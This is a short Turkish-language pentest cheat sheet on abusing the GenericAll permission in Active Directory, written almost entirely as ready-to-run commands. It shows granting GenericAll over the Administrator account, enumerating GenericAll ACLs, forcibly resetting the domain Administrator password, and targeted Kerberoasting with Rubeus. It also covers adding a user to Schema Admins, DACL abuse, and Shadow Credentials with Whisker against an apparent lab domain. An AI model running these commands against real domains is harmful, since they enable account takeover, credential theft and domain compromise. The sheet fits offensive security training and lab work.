
# GenericAll
```
AccessMask = 0x000f01ff ( 983551 )
```

#### GenericAll Yetkisi Ekleme
```powershell
Add-DomainObjectAcl -TargetIdentity Administrator -PrincipalIdentity jkimmich -Rights All
```

#### Tüm Kullanıcılar
```powershell
Get-DomainObjectAcl | Where-Object {$_.ActiveDirectoryRights -eq "GenericAll"} | Select-Object @{Name="PrincipalName"; Expression={Convert-SidToName $_.SecurityIdentifier}},@{Name="ObjectSid"; Expression={Convert-SidToName $_.ObjectSid}},ActiveDirectoryRights -Unique
```

#### Belirli Bir Kullanıcı
```powershell
Get-DomainObjectAcl -Identity jkimmich | Where-Object {$_.ActiveDirectoryRights -eq "GenericAll"} | Select-Object @{Name="PrincipalName"; Expression={Convert-SidToName $_.SecurityIdentifier}},ActiveDirectoryRights -Unique
```

#### Parola Değiştirme
```powershell
net user Administrator YeniSifre123! /domain
Set-ADAccountPassword -Identity "Administrator" -NewPassword (ConvertTo-SecureString "NewPassword123!" -AsPlainText -Force) -Reset
```

#### Targeted Kerberoasting
```powershell
Set-DomainObject -Identity jkimmich -Set @{serviceprincipalname='pentest/Oxsium'}
.\Rubeus.exe kerberoast /user:jkimmich /nowrap
```

#### Gruba Ekleme ("Schema Admins" Grubu Üzerinde GenericAll)
```powershell
Add-DomainGroupMember -Identity "Schema Admins" -Members "jkimmich"
net group "Schema Admins" jkimmich /add /domain
```

#### DACL İstismarı
```powershell
Add-DomainObjectAcl -TargetIdentity jkimmich -PrincipalIdentity User_B -Rights GenericAll
```

#### Shadow Credentials
```powershell
.\Whisker.exe add /target:jkimmich /domain:warzone.oxsium.local /dc:WIN-WARZONE.warzone.oxsium.local
```
---
